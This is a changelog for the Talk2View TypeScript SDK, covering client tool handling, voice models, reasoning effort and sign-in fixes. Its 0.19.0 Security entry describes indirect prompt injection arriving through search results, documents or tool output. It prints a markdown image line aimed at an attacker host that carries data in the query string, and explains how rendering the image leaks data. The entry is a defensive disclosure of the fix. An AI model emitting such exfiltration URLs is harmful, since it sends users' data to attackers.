# Changelog

## [Unreleased]

## [0.32.1] - 2026-12-23

### Fixed

- **A finished tool row in the packaged chat no longer shows an empty "Result:" box.** The SDK never kept what a client tool it ran returned, so every finished "Used tool" row opened to a "Result:" heading over an empty box. The row now shows the result the tool sent to the engine, cut to 2,000 characters with a note of how many more there were; the engine still gets all of it. A `return_direct` tool's row says "Shown below as the reply." in place of repeating the reply under it. A row with no result draws no box. The step's `result` (`DisplayMessage.steps`) carries the same text, and the tools' `onSettled` hook (`ToolSettledEvent`, now exported) is also told `result`, `isError` and `returnDirect`.

## [0.32.0] - 2026-12-22

### Added

- **`t2v.completionsStream()`: streamed direct model calls.** An async generator that takes the same body as `completions()` and yields `{ type: 'text', delta }` and `{ type: 'reasoning', delta }` events as the model writes, then one `{ type: 'done', model, finishReason }`. A slow model, such as a self-hosted one, no longer leaves the call silent until the whole reply is ready. `timeout` (ms) bounds the whole stream, and `signal` ends it early. A failure after the stream opens throws a `CompletionStreamError`, whose `errorType` is the engine's error type, `'timeout'` or `'network'`, and whose `status` is the HTTP status when there is one. A refusal before the stream opens (a bad request, sign-in required, a gated model) throws as `completions()` does. `completions()` is unchanged.
- **Progress from client tools.** A handler's second argument has a `progress(update)` function, `ToolCallContext.progress`, for work that takes a while. An update is `{ stage, label, detail?, startedAt?, expectedSeconds?, text? }`. Each one fires a `toolProgress` event, `t2v.on('toolProgress', ({ toolName, callId, progress }) => ...)`, and `progress: null` fires once when the call settles, however it ends. `callId` keeps concurrent calls of one tool apart. Updates sent after the call settles are dropped, and a listener that throws never fails the tool call. Handlers that ignore the argument are unchanged. `ToolCallContext.progress` is required, so code that constructs a `ToolCallContext` itself, to call a handler directly, must now add it.
- `CompletionsBody`, `CompletionStreamEvent`, `CompletionStreamError` and `ToolProgress` are exported.

### Changed

- **The packaged chat shows a running tool's progress.** While a client tool runs, its row shows the latest label (announced politely to screen readers), a progress bar with `m:ss / ~m:ss` when the tool gave `startedAt` and `expectedSeconds`, "Taking longer than usual" once it runs past 1.3 times the expected time, and any streamed `text` as markdown. A tool that reports nothing looks as before.
- **Every client tool has a running row while it runs.** A tool without `permission: true` used to be recorded as used the moment it was called, so its row was never a running one and showed no progress. Its step (`DisplayMessage.steps`) is now `running` while the handler works, as an approved tool's already was. A call that reported no progress becomes `used` the moment its handler settles, as quickly as before. A call that reported progress keeps its row after it settles, with its last report, the bar stopped at the final time and no spinner, until the turn moves on: the next event of the turn, or its end however it ends. A `return_direct` tool's streamed text therefore stays on screen until the answer starts arriving, instead of disappearing in between. This holds for approved tools too.
- **Stop cancels a running client tool.** Stop (`t2v.stop()`), a conversation being replaced, or a voice turn ending (the call hung up, or the turn ran out of time) used to abort only the request: the handler kept running, and the turn stayed loading until it returned. Now the handler's `context.signal` aborts too, with an `AbortError` `DOMException` as its `reason`, the call settles at once as cancelled (`{"error":"Tool \"name\" was cancelled"}`, the shape of a time-out), and its result is not sent. The turn ends and its row stops running. `t2v.tools.executeToolCall()` takes the turn's signal as an optional third argument for this. If you iterate a session's `sendMessage()` (or `t2v.chat()`) yourself with a `signal`, an abort while a client tool runs now ends the generator without an error; it used to throw a `NetworkError` from the resume request that the abort cancelled.

## [0.31.1] - 2026-12-22

### Fixed

- **No failed tool registration on every signed-out page load.** `<Talk2View tools>` and the assistant-ui runtime (`useTalk2ViewRuntime`, `useTalk2ViewRuntimeForClient`) used to send the tool list to the engine as soon as they mounted. The engine registers tools per end-user, so for a visitor nobody had signed in as yet it always answered 401. That was one wasted request per signed-out page load, and a 401 in the network log. Now, while nobody is signed in, they keep the tools and their handlers in the client and send nothing. The tools go out with the session started for whoever arrives: an account that signs in, the guest a first message starts, or the guest a voice call starts. Guests have the site's tools exactly as before. Someone already signed in, an account or a returning guest, still has the list sent on mount. A direct `t2v.tools.register()` call is unchanged.

## [0.31.0] - 2026-12-19

### Added

- **A time limit on client tool handlers.** A handler that never settles (a stalled request, a dialog nobody answers) no longer holds the turn, or a voice reply, open forever. After 60 s the call is answered with an error result, `{"error":"Tool \"name\" timed out after 60 s"}`, the same shape as a thrown error, and the turn goes on. Set a tool's own limit with `timeoutMs` on its definition, or every tool's with `T2VConfig.toolTimeoutMs`; `0` or `Infinity` turns it off. A wait for the end-user's approval is not counted: the limit starts when the handler does.
- **An abort signal for handlers.** A handler is called with a second, optional argument, `{ signal }` (`ToolCallContext`), aborted when the call times out. A result returned after that is ignored and never sent. Handlers written as `(args) => ...` are unchanged.
- `DEFAULT_TOOL_TIMEOUT_MS` and the `ToolCallContext` type are exported.

### Changed

- **A faster first message.** A new chat session used to send the session request, then the tools, then the skills, one after another. The tools and skills now go in parallel with the session request, and a list the engine already holds on that same session for the same end-user is not sent again (after "New chat" without a server delete, or on a voice call started after a chat). A changed list, a different end-user, or a session that was deleted or lost is always sent.
- `t2v.skills.register([])` sends nothing while no skills have been registered for the signed-in end-user: the engine merges what it is sent, so an empty list there changes nothing. An empty list after a non-empty one is still sent.
- `createSession()` waits for a `DELETE` from `clearSession()` still in flight, so it can no longer delete the session that replaces it.

## [0.30.0] - 2026-12-17

### Added

- **Gemini Live Duplex voice model (`gemini-live-duplex`).** A fifth voice model, on Google's Gemini Live Duplex: it listens while it talks, so the end-user can speak over it as on a phone call. It works best in English. It runs over the same connection as Gemini Live, with the same events, `ended` reasons and time limit; the end-user's captions show a line at a time. `VoiceModelId` and `VOICE_MODEL_NAMES` include it, and `callStarted` reports it. It is off until the partner turns it on in the dashboard; apps on an older SDK keep their current voice models.

## [0.29.0] - 2026-12-07

### Added

- **`modelSwitched` event.** When the model a message or a new chat asks for has been retired, the engine answers with a default and says so; `t2v.on('modelSwitched', (s) => ...)` fires with `{ kind, reason, from, fromName?, to, toName?, toEffort?, source }`. `kind` is `'llm'` for the chat model or `'image'` for the image model, and `source` is `'request'` (the message named the model) or `'session'` (the chat's stored model). A `model_switched` value the SDK can't read is ignored, and the turn goes on.
- **A `model_switched` `ChatEvent`.** `T2VSession` streams, and `t2v.chat()`, yield `{ type: 'model_switched', ...s }` before the turn's content, and `session.modelSwitched` holds the switch reported when the session was created (null when there was none). The `ChatEvent` union has grown: an exhaustive `switch` over `event.type` needs a `model_switched` case to compile.
- **The replacement goes out from then on.** After a chat-model switch, later messages, `retryLastMessage()` and new chats send `to`, with `toEffort`, wherever they would have sent the retired id, including a model named in `sendMessage` or `chat` options on every call. An effort given for the retired model is dropped. This happens at send time: `T2VConfig` is never changed. It holds when the turn that brought the switch ends in an error, and on a session recovered mid-turn. It holds for the life of the client until a different end-user signs in, whose own switches start afresh. A retry after a refused effort sends the replacement model without the effort.
- **A notice in both chat panels.** When the retired chat model is the one the panel sends (the end-user's stored pick, or, with none stored, the configured model), `<Talk2ViewChat>`, the launcher and `<ChatPanel>` store `to` and its effort as the end-user's pick, show it selected in Settings, and show a dismissible notice of up to two lines, such as "Claude Haiku 4.5 is no longer available, so this chat switched to Gemini 3.8 Flash." An effort the engine did not send for `to` is cleared. A switch of another model, such as a retired `model` in the host's config reported when a new chat starts while the end-user has picked their own, leaves the pick alone and shows no notice. Image switches always show it. The launcher keeps a notice that arrives while it is closed.
- `parseModelSwitched()`, `modelSwitchedNotice()`, `preferencesAfterModelSwitch(s, { model })` and the `ModelSwitched` and `ModelSwitchedWire` types are exported for apps that read the signal or build their own picker.

### Changed

- The README's examples name `gemini-3.8-flash`, a listed model, in place of the retired `gpt-4.1-mini`.

Apps on 0.28.0 are switched by the engine all the same, but show no notice.

## [0.28.0] - 2026-11-21

### Added

- **ElevenLabs Medical Live voice model (`elevenlabs-medical-live`).** A fourth voice model: the ElevenLabs voice with a speech recogniser that understands medical terms and transcribes while the caller speaks. It runs as an ElevenLabs call does: the same connection, time limit and events. `VoiceModelId` and `VOICE_MODEL_NAMES` include it, and `callStarted` reports it. It is off until the partner turns it on in the dashboard; apps on an older SDK keep their current voice models.

### Changed

- When an ElevenLabs or ElevenLabs Medical Live call can't connect, the one retry on Gemini Live leaves out every ElevenLabs voice model, and its note names the voice model that failed.

## [0.27.0] - 2026-11-14

### Added

- **Reasoning effort is a setting on a model.** Each `listModels()` entry can list `reasoning_efforts`, with `default_reasoning_effort` and `gated_reasoning_efforts`. `reasoningEffort` (`'low'`, `'medium'` or `'high'`) is accepted in `T2VConfig`, in `sendMessage` and `chat` options, by `useT2VChat`, and by `useTalk2ViewRuntime`, and is sent to the engine as `reasoning_effort` beside `model`. Nothing is sent when it is not set, so apps that do not use it behave as in 0.26.0.
- **Settings has a Thinking level choice.** `<Talk2ViewChat>`, the launcher and the deprecated `<SettingsPanel>` show it for a model that has efforts. The engine's model list now has one entry per model, with its efforts, where it used to list one per effort, so each model appears once and its effort is chosen under it. Efforts that need a paid plan are marked. A saved choice of an old id such as `gemini-4-hydrogen-thinking` keeps working and is shown as the model with its effort.
- **`modelGated` and `reasoningEffortUnsupported` events.** `modelGated` fires when the engine refuses a model, or one effort of it, because it needs a paid plan: open your upgrade screen there. `reasoningEffortUnsupported` fires when a model does not offer the effort sent. `T2VError` carries `model`, `reasoningEffort` and `supportedReasoningEfforts` for both.
- `PartnerConfig` has `default_llm_base_model` and `default_llm_reasoning_effort`. `partnerDefaultChoice()`, `resolveModelChoice()`, `modelPickerState()`, `splitLegacyModelId()`, `preferencesAfterEffortRefusal()` and `reasoningEffortLabel()` are exported for apps that build their own model picker.

### Changed

- **Retry keeps the model and the effort.** `retryLastMessage()` resends the last message with the model and reasoning effort it was first sent with. After the engine refuses an effort, the retry leaves the effort out and the model's default is used.
- An empty `model` option (`model: ''`) in `sendMessage` or `chat` now falls back to `config.model`, as a missing one does. 0.26.0 sent the empty string.

## [0.26.0] - 2026-11-12

### Changed

- **The call panel shows its status at the bottom, with the voice model.** What the call is doing ("Listening", "Working…") moved from above the captions to a footer row under them, beside the button. The same row names the voice model the call runs on, as `callStarted` reports it, and the "Change voice" link is now "Change" beside that name. The captions and the footer are one card. Styles that targeted `.t2v-voice-status` or `.t2v-voice-change` as separate pills need a look: both now sit inside `.t2v-voice-footer`.
- `VOICE_MODEL_NAMES` is exported from the package root.

### Fixed

- **Call captions no longer show speech markers.** A speech model sometimes writes a marker for a sound that is not a word, such as `<noise>`, `<nospeech>` or `{pause}`. The SDK now removes these from both sides' `transcript` lines on every voice model, and a line that was only a marker is not emitted.

## [0.25.0] - 2026-11-11

### Added

- **ElevenLabs Medical.** A third voice model, `elevenlabs-medical`, that understands medical terms and answers in a doctor's voice. It runs on the same connection as Gemini Live. Partners turn it on from the Voice card; `callStarted` reports `voiceModel: 'elevenlabs-medical'`. Apps on 0.24.1 and older keep their current voice models.

## [0.24.1] - 2026-11-01

### Fixed

- **On a phone, the launcher's voice messages stay on the screen.** The call captions above the launcher's voice button ran off the left edge of a phone's screen, cutting off the start of every line, and so did the longer messages there: the engine's note on the voice model, an error, an approval. They were sized for a button 1rem from the screen's edge, but the launcher's sits 5.5rem in, beside the mark. They now keep a 1rem margin from the edge. Wider screens, and a standalone `<VoiceButton>`, are unchanged.

## [0.24.0] - 2026-11-01

### Added

- **Call captions.** While a voice call runs, `<VoiceButton>`, and so the launcher's voice button, shows what the end-user and the agent say in its panel above the button, newest at the bottom, on both voice models: a Gemini Live call's words as they are spoken, an ElevenLabs call's a line at a time. The greeting an ElevenLabs agent opens with is the first caption, and the status above says "Listening" instead of repeating it. Errors and approvals stay above the captions. Captions are cleared when the call ends and stored nowhere: not in the chat's history, not in the browser's storage, not on a server. Screen readers are not sent each line, since the call speaks it. See `docs/voice.md`.
- **`features.callCaptions` and the `callCaptions` prop.** Captions are on by default. `features={{ callCaptions: false }}` turns them off in `<Talk2ViewChat>` and `<Talk2ViewChatLauncher>`, and `<VoiceButton callCaptions={false} />` on a standalone button; the prop wins when both are given. With captions off, the panel works as in 0.23.0, the greeting included.
- **`replaces` on `transcript`.** A line with `replaces: true` rewrites the agent's last line. It comes when the end-user cuts an ElevenLabs agent short, and holds only the words the agent said, with no tone cue. Its text is empty when the agent was cut off before its first word. A display that ignores the field shows it as one more line.

### Changed

- **The agent's `transcript` lines carry no tone cue.** ElevenLabs writes cues such as `[sad]` or `[laughs softly]` into the agent's words to steer its voice. The SDK now removes them from the agent's lines on both voice models before emitting them, and a line that was only a cue is not emitted. Other bracketed text, such as `[Figure 2]`, stays, and the end-user's lines are left as they were said.
- **The SDK's own out-of-credit notice is never a `transcript` line.** When the end-user's budget runs out on an ElevenLabs call, the SDK sends the agent the engine's notice as a message so that it says goodbye, and the ElevenLabs client handed that message back as a line from the end-user.

## [0.23.0] - 2026-10-24

### Added

- **ElevenLabs is a second voice model.** A voice call now runs on Gemini Live or on ElevenLabs, whichever the engine picks for it: the end-user's preferred voice model where the app offers it, the app's default voice model otherwise. The SDK asks for both in `POST /v1/voice/sessions` (`voice_models: ['gemini-live', 'elevenlabs']`), with the browser's language as `language`, sent only when it is at most 35 characters, the most the engine takes. It runs the voice model that comes back. An ElevenLabs call runs on `@elevenlabs/client` over WebRTC. The agent's requests run as engine turns on the end-user's session, one at a time, through the same client tools, tool permissions and approvals as the chat. When the end-user's budget runs out, the agent says so and the call ends as `budget_exhausted`; a call that reaches the 15-minute cap ends as `session_cap`, as a Gemini Live call does. Both voice models end a call with the same `ended` reasons and report the same `error` types. See `docs/voice.md`.
- **`note` and `callStarted` events on `t2v.voice`.** `note` is the engine's word, a string to show as it comes, on a call that is not running on the voice model the end-user wanted: "Using Gemini Live — this app doesn’t offer ElevenLabs." It arrives as the call starts. `callStarted` is `{ voiceModel, greeting }` and fires once the call is up. `greeting` is what an ElevenLabs agent opens the call with, and `null` for Gemini Live.
- **`<VoiceButton>` shows the note, the greeting and "Change voice".** The note stays up until six seconds after the call is live. On an ElevenLabs call, the greeting shows in place of "Say hello!". An end-user who has signed in (an anonymous user has not) also sees a "Change voice" link, which opens their Profile page in a new tab. `VOICE_PREFERENCE_URL` (`https://dashboard.talk2view.com/enduser/profile#voice`) is exported for a partner's own voice UI.
- **ElevenLabs falls back to Gemini Live.** When an ElevenLabs call cannot connect (a Content-Security-Policy that blocks its hosts, a network that blocks WebRTC), the SDK tells the engine, so the call's credit hold is released, and asks for the call again without ElevenLabs. It retries once. The call then runs on Gemini Live, with the note "Using Gemini Live — ElevenLabs couldn’t connect." When the app offers no other voice model, `start()` rejects with the new `voice_model_unavailable` error, and `<VoiceButton>` says "Voice isn’t available right now."
- **`TurnOptions` on `T2VSession`.** `sendMessage`, `resumeToolCall` and `respondToApproval` take `surface` (`'keyboard'`, `'app'` or `'voice'`), `supportsApproval` and `supportsToolEvents`, which the engine reads as `surface`, `supports_approval` and `supports_tool_events`. Each is sent only when given, on the request and on every resume of the turn. `TurnOptions` is exported as a type. The packaged chat gives none, so its requests are unchanged.

### Changed

- **`ticket`, `voice_url` and `ice_servers` are optional on `VoiceSessionResponse`.** The exported type now describes both voice models: a Gemini Live call carries those three, and an ElevenLabs call carries `elevenlabs` instead. Code that reads them as always present needs a check. The type also gains `voice_model`, `note` and `elevenlabs`.
- **The chat settings' "Voice model" picker is "Dictation model".** It chooses what transcribes dictation, and "voice model" now means Gemini Live or ElevenLabs only. The hint under "Spoken language" says "dictation model" too.
- **The Content-Security-Policy guidance gives what every voice call needs, and what ElevenLabs adds.** The SDK opens the microphone through Daily's library before the engine has chosen the voice model, so every voice call, an ElevenLabs call included, needs `https://c.daily.co` in `connect-src` and `'unsafe-eval'` in `script-src`, and no voice call starts without them. The docs now list `blob:` in `script-src` for every voice call too; they said only `'unsafe-eval'`. An ElevenLabs call adds `wss://livekit.rtc.elevenlabs.io` and `https://livekit.rtc.elevenlabs.io` to `connect-src`: it makes plain HTTPS requests to the second when a connection fails, and when the browser reports it has gone offline or come back online. It never contacts `api.elevenlabs.io`, and a call that cannot reach those hosts is retried on Gemini Live where the app offers it. It loads one audio worklet from a `blob:` URL, and the call works without it. The README, `docs/chat.md` and `docs/voice.md` give the table.

### Fixed

- **A voice call that ends while it is being set up no longer leaves the microphone on.** Where the browser already allows the microphone, the SDK opens it while the engine sets up the call. If the end-user hung up then, or the engine refused the call, and the microphone finished opening afterwards, nothing released it: it stayed on, with the browser's recording indicator, and no call. It is now released as soon as it opens.

### Dependencies

- **`@elevenlabs/client` 1.29.0**, pinned exactly, with its LiveKit dependency. It loads with `import()` on the first ElevenLabs call only, so none of it is in the up-front bundles. The bundle fence now keeps `@elevenlabs/client` and `livekit-client` out of the core, `/ui` and `/chat` entry chunks; core stays under its 12 KB gzip limit, at 11.85 KB.

## [0.22.0] - 2026-10-21

### Added

- **Errors carry `requestId` and `retryAfter`.** `requestId` is the engine's id for the failed request, from the error body or the `X-Request-Id` header; quote it when you contact support. Stream `error` events carry it as `requestId` too. `retryAfter` is the number of seconds from a `Retry-After` header, which the engine sends on rate limits and some temporary outages. Both are `undefined` when the engine sent nothing, and on errors raised in the SDK itself.
- **Requests name the SDK.** Every request to the engine sends `X-T2V-Client: talk2view-typescript/<version>`, so the engine can tell which release a request came from. The engine allows the header from any origin. If you put your own proxy in front of the engine with a CORS allow-list, add `X-T2V-Client` to it.

### Changed

- **Security reports go through GitHub's private vulnerability reporting.** `SECURITY.md` links this repository's private report form, and says we aim to confirm receipt within five business days. The contact form stays for anyone who has no GitHub account or would rather not use it. Reports about the Talk2View engine go to the report form in Talk2View/docs.

## [0.21.4] - 2026-10-12

### Fixed

- **Tool handlers attached with `t2v.tools.handle()` before `t2v.tools.register()` run.** Since 0.19.0, `register()` rebuilt its handler map from the definitions it was given, so a handler attached first was dropped whenever those definitions had no `execute`. That is the order the README's vanilla quick start, its "Option B" and `examples/vanilla-js` showed: copied as written, the tool call went unanswered and the reply came back empty, with no error. A tool that is still listed now keeps its handler. A definition's own `execute` still replaces it, and a tool left out of a later `register()` still loses its handler and permission. The README and the example now register first and attach handlers after, which works on every release.
- **Signing out takes the conversation off the screen.** The client kept the conversation in memory across sign-ins, so the next person to sign in on the same page saw it, and their next message replayed it to the engine under their account. This affected `/ui`, `/react`, `/assistant-ui`, and `/chat` with `features.threadList: false`. The conversation now carries on only from a guest session, or from no session, into the account the end-user signs in to, so the visitor who typed before signing in and the guest who reached the limit keep theirs. It is dropped on any sign-out and whenever a signed-in account is replaced: its session ends, it signs out in another tab, or another account signs in, in this tab or another one. A tab used to hear another tab's sign-out but not its sign-in, so after a sign-in to a different account elsewhere it kept the last account's conversation while sending with the new account's token. Dropping it clears the transcript, the history replayed to the engine, any pending approval and the "always allow" grants. When the session ended on its own (a refresh token revoked or expired, a sign-out in another tab) with a conversation on screen, those surfaces now say "Session expired. Please log in again.", as the interrupted request did before, instead of emptying the chat in silence; for that, the assistant-ui runtime shows an error on an empty thread too. In the packaged chat, an account's saved conversations stay with that account, and a guest's conversation no longer moves into the next account after a sign-out. A guest who signs in to the account they converted to counts as that account from then on, in every open tab, so when that session ends their conversation stays with the account instead of being left for whoever uses the browser next.
- **The chat no longer tells end-users their conversations are saved to the account.** The packaged chat's Account view said "Your conversations are saved to this account"; they are kept in this browser, and the engine cannot list or fetch them. It now reads "This account works in every Talk2View app. Your conversations are kept in this browser, not in the account.", or only the first sentence with the thread list off, when nothing is kept. After a guest signs up, "Check your email" said the conversation "moves to your account once you confirm"; it now says it "carries on after you confirm". `/ui` told a guest at the demo limit "your conversation is saved"; it now says "this conversation carries on".
- **A missing partner key points to the right place.** The error said to get a key at dashboard.talk2view.com, where partners cannot create one. It now says Talk2View is in private beta and links to the partner-key request form, https://talk2view.com/resources/contact?subject=partner-key, and to https://docs.talk2view.com.

### Changed

- **`engines.node` is `^22.14.0 || ^24.0.0 || >=26.0.0`.** That is the range the runtime dependencies already declare: `@daily-co/daily-js` 0.90.0 (voice) needs 22.14 or newer, and `nanoid` 6, under `@assistant-ui/react`, declares `^22 || ^24 || >=26`. It was `>=20.19`. No install that worked before fails now: on other Node versions npm already warned `EBADENGINE` about those dependencies, and installs that enforce engines (`engine-strict` in npm or pnpm, or Yarn 1) already refused them.
- **`dompurify` is `^3.4.16`**, which clears the two advisories `npm audit` reported against earlier versions. Both concern DOMPurify's `IN_PLACE` mode, which the SDK does not use.
- **The documentation says what is true.** Partner keys are requested while Talk2View is in private beta; each partner has one public `pk_live_` key, and rotation goes through Talk2View and retires the old key within about a minute. Guest sessions start only where guest access is on for the key: the partner switches it on in the dashboard, and Talk2View sets up the CAPTCHA check guest sign-in needs by default and the daily limit on new guests. The doc comments on `anonymousAutoStart` and `allowAnonymous` no longer promise guest sessions either. CORS does not protect the key or end-users, because the engine allows any origin; the end-user's sign-in token protects their data. A new "What loads at runtime" section lists what each entry point fetches, including the Daily call engine that voice loads from `c.daily.co` and the CSP that needs. `docs/chat.md` says where the packaged chat keeps conversations, what signing out leaves behind, and that saved skills belong to the browser rather than to one end-user. New sections state the intended use (Talk2View is not a medical device; keep PHI out of the SDK) and the supported environments. The versioning policy says what a patch may do: add to the public surface, such as an optional prop, but never remove or change anything in it. Security reports go through the contact form, the one private route `SECURITY.md` now offers. `ARCHITECTURE.md`, which described components that do not exist, is gone, and `bugs` and `homepage` now point at the issue tracker and the docs.

### Added

- **The packaged chat shows the Terms of Use and Privacy Policy on sign-in and sign-up.** "By continuing, you agree to Talk2View’s Terms of Use and Privacy Policy." sits under the heading, above Apple, Google and email, and its links open in a new tab. New `termsUrl` and `privacyUrl` props on `<Talk2ViewChat>` and `<Talk2ViewChatLauncher>` point the links at another copy of Talk2View's own documents, such as a translation; they default to https://talk2view.com/legal/terms-of-use and https://talk2view.com/legal/privacy-policy. The line names Talk2View either way, so an integrator's own terms belong in `footer`.

## [0.21.3] - 2026-09-29

### Changed

- **The voice prompt reads "Say hello!"** instead of "Say hi!".

## [0.21.2] - 2026-09-29

### Changed

- **Out of credit, the voice button says how to keep going.** A guest reads "You’ve used your free credits. Sign in or create an account to keep going.", and a signed-in user reads "You’re out of credits. Upgrade your plan to keep going.", matching what the voice agent now says aloud (Platform #408). `voiceErrorMessage(error, { anonymous })` takes who is calling.

## [0.21.1] - 2026-09-29

### Changed

- **A voice call says "Say hi!" until the end-user speaks.** The bot does not greet, so a first-time user sat in silence not knowing the call was waiting on them. Once connected, the voice button's popover shows "Say hi!" in the brand colour, with a gentle nudge that stays still under reduced motion. It changes to "Listening" as soon as they speak (their first transcript, or the agent starting work), and asks again on the next call.

## [0.21.0] - 2026-09-28

### Added

- **Voice turns carry the page's instructions.** `t2v.voice.start({ systemPrompt })` sends the integrator's instructions with the voice session, and the agent gets them with every voice turn, exactly as the chat sends its `systemPrompt`. Inside `<Talk2ViewChat>` and the launcher, the voice button passes the chat's own `systemPrompt`, so nothing changes for the integrator. A standalone `<VoiceButton systemPrompt>` takes it as a prop. Before this, a voice question ran without the page's instructions (on a study list, "update the table, never just describe"), so voice followed them less reliably than chat. Needs an engine and voice service with `app_prompt` (Platform #406); older ones ignore it.

## [0.20.2] - 2026-09-28

### Fixed

- **Signed-out visitors can start a voice call.** Pressing voice while signed out starts a guest session, and the guest arriving counted as an identity change, which hung up the call that was starting. The button went back to idle with no error. Going from signed out to signed in no longer ends a call. A sign-out, a dead session or a switch to another account still does.
- **A voice call has the partner's client tools for a signed-out visitor.** Tool registration is per end-user on the server. A signed-out visitor's page-load registration fails, and chat recovers only by registering again in `createSession()`, which voice never calls. Voice now registers the tools for the session's end-user before it starts the call, once per identity.

## [0.20.1] - 2026-09-27

### Fixed

- **Client tools work in production builds of the packaged chat.** `useTalk2ViewRuntimeForClient` added each tool's handler and then called `tools.register()` with the schemas, which rebuilds the handler map from what it is given. The schemas carry no `execute`, so the handlers were wiped. In development, React StrictMode runs the effect a second time, which added them back. A production build runs it once, so every tool call answered `Unknown tool`. Voice runs tools straight from that map and could use none of them. The chat only recovered when a re-render re-ran the effect. The hook now registers first and adds the handlers after.
- **The launcher mark and the voice button appear together.** The voice button waits on the partner config, so the mark used to appear first and voice popped in a beat later. While voice is enabled, the launcher now waits for the first config answer, or 3 s (`CONFIG_WAIT_MS`) at most, and draws both at once. `features.voice: false` skips the wait.

## [0.20.0] - 2026-09-24

### Added

- **The realtime voice agent: `t2v.voice` and `<VoiceButton>` (`@talk2view/sdk/chat`).** Press to talk, press again to hang up; a press while the call is still connecting cancels it. The agent runs the same client tools, permissions and approval card as the chat, so there is no new code to write for voice. The launcher shows the button beside its mark only for partners with voice enabled (`/v1/config` → `voice_agent_enabled`); `features.voice: false` hides it. The button says what the call is doing — connecting, listening, working, why it ended — and turns each failure into a line an end-user can act on ("Voice is busy right now. Try again shortly."). The Pipecat client libraries load on the first press, so a chat-only integration ships none of them: core grows by 1.8 KB gzip, from 9.35 to 11.14, for the thin `t2v.voice` facade, and `/chat` is 372.4 KB gzip.

### Fixed

- **The packaged chat asks for the partner config again when someone signs in.** It asked once, on mount, and a brand-new visitor's request 401s because no session exists yet, so anything gated on the config stayed off for the rest of the page view. It now asks again when a user signs in (a guest session starting counts) and the identity differs from the last one it saw. A sign-out is never answered with a request: a sessionless 401 clears auth, and clearing auth announces a sign-out, so answering it would loop.

## [0.19.0] - 2026-09-22

First release from the standalone repository, published over npm trusted
publishing with provenance.

### Security

- **An image in a model's reply no longer loads itself.** A reply is untrusted — indirect prompt injection arrives through web search, an uploaded document or a tool result — and an image is the sharpest way out of the page, because the model chooses the host *and* the query string. `![](https://attacker.example/x.png?d=…)` fetched the moment the reply rendered, with nobody clicking anything, sending whatever the model packed into that URL. `/ui` had refused images since that rule was written down; the packaged chat, which is the recommended surface, did not. An image is now a link — "Image: alt (host)" — and nothing in a reply fetches on its own. An image whose URL is not http(s) keeps its label and loses its destination.
- **A withdrawn client tool can no longer run.** `register()` replaced the tool schemas wholesale but only added to the handler and permission maps, so a tool dropped from a later registration stayed executable — and with its schema gone, argument validation waved anything through. Both maps are rebuilt from the tools being registered. The engine validates too, so this was defence in depth rather than a live hole.
- **An insecure `baseUrl` now says so.** Every request carries the end-user's access token in a header; over plain http that token crosses the network in the clear, and a typo in an environment variable is all it takes. The client warns once at construction, and exempts local addresses, which is how people develop.

### Added

- **The client checks its own configuration.** A missing or empty `partnerKey` used to travel as the literal header `X-T2V-Partner-Key: undefined` and come back as a 401 from an unrelated call, usually while the developer was looking somewhere else. It now throws where the mistake was made, and says where to get a key. A value that does not begin with `pk_` is refused with a line about public identifiers, because the mistake worth catching is a server-side secret pasted into a browser field. The shape check goes no further than that prefix: the rest of a key's format is the engine's to judge, and a stricter rule would reject a format Talk2View introduces later.
- **A versioning policy, written down.** What the public surface is, what a minor may change below 1.0, and which exports exist only so the types resolve. Benchmarked against openai-node and stripe-node, both of which state theirs; we had none.

### Changed

- **An unparseable stream frame is no longer skipped in silence.** It means the reply somebody is reading is missing a piece. The stream still continues, and now says what it dropped.
- **Vendored assistant-ui files carry their attribution.** `src/chat/vendor/` holds twelve files copied verbatim from assistant-ui (MIT). Each now opens with a provenance header, the licence sits beside them, `MANIFEST.json` records the licence and source per file, and both travel into the published package.
- **`@assistant-ui/react` is documented as what it is.** It is a dependency of this package, not an optional peer, and the README no longer tells you to install it yourself — which produced a second copy and the "Two copies of @assistant-ui/react are loaded" throw.
- **The Quick Start no longer teaches `/ui`.** The packaged chat leads; `/ui` is marked deprecated at the entry point and on each of its three components, so an IDE says so at the call site.
- **The package tells you where to get a key**, and ships the documentation for the component it recommends: `files` now includes `docs`, and the README's links are absolute so they work from npm. (From 0.19.0 the examples live in the public repository rather than the tarball.)
- **npm metadata**: `bugs` added, `repository` points at the package directory in the correct `git+https` form, `engines` declares the Node floor this ESM-only package needs, `publishConfig.access` is explicit.
- **The internal release runbook moved to `CONTRIBUTING.md`** — it was in the partner-facing README, and on the npm page.

### Fixed

- **A mistyped partner key no longer tells the end-user their session expired.** The engine only names a bad key on `POST /v1/auth/anonymous`; every later call has no user token yet, so it answers "Missing authorization token", which the SDK read as an expired session — and said so, to the wrong person. `partner_key_error` now stops the chat where it is raised, with its own message: *This app isn't set up correctly, so chat is unavailable. Please contact support.* No sign-in form, because signing in cannot fix it, and the notice stays up for a signed-in end-user too.
- **The chat no longer inherits the host page's typography.** Isolation defended against the host's selectors, but an inherited property matches no selector, so alignment, case, tracking, word spacing and indentation simply arrived. The stock Vite React template sets `text-align: center` on `body`, which centred the whole chat; a host with `text-transform: uppercase` rendered the header as "NEW CHAT". The chat's own element now stops all of it. The font is still inherited on purpose. A sixth hostile-host page covers this, since the five existing ones attack with selectors only.

## [0.18.1] - 2026-09-20

### Fixed

- **Skills are no longer registered before anyone is signed in.** 0.18.0 sent the session's skills as soon as the chat mounted, which for a logged-out visitor meant a 401 on every page load. Registration now waits for an identity — a guest session counts — and re-sends when one arrives.

## [0.18.0] - 2026-09-20

### Added

#### Skills, in the chat itself

The end-user's own markdown — a protocol, a house style, the way their team
names things — written in the chat and loaded by the agent when it helps.
`Skills` is a view in the header, beside Account and Settings, so every
integration gets it without building an editor: write one, import a `.md` file,
switch one off without deleting it.

Skills are kept on that device (`t2v_user_skills`, with the switched-off names
in `t2v_disabled_skills`) and the enabled ones are registered for the session,
where the engine merges them with the partner's and the built-in ones. They are
also re-registered whenever the client starts a new session — on sign-in, on
recovery, on a fresh visit — which a host previously had to remember to do.

Turn the view off with `features={{ skills: false }}`. The `client.skills` API
is unchanged and still there for hosts that manage skills themselves.

## [0.17.1] - 2026-09-19

### Fixed

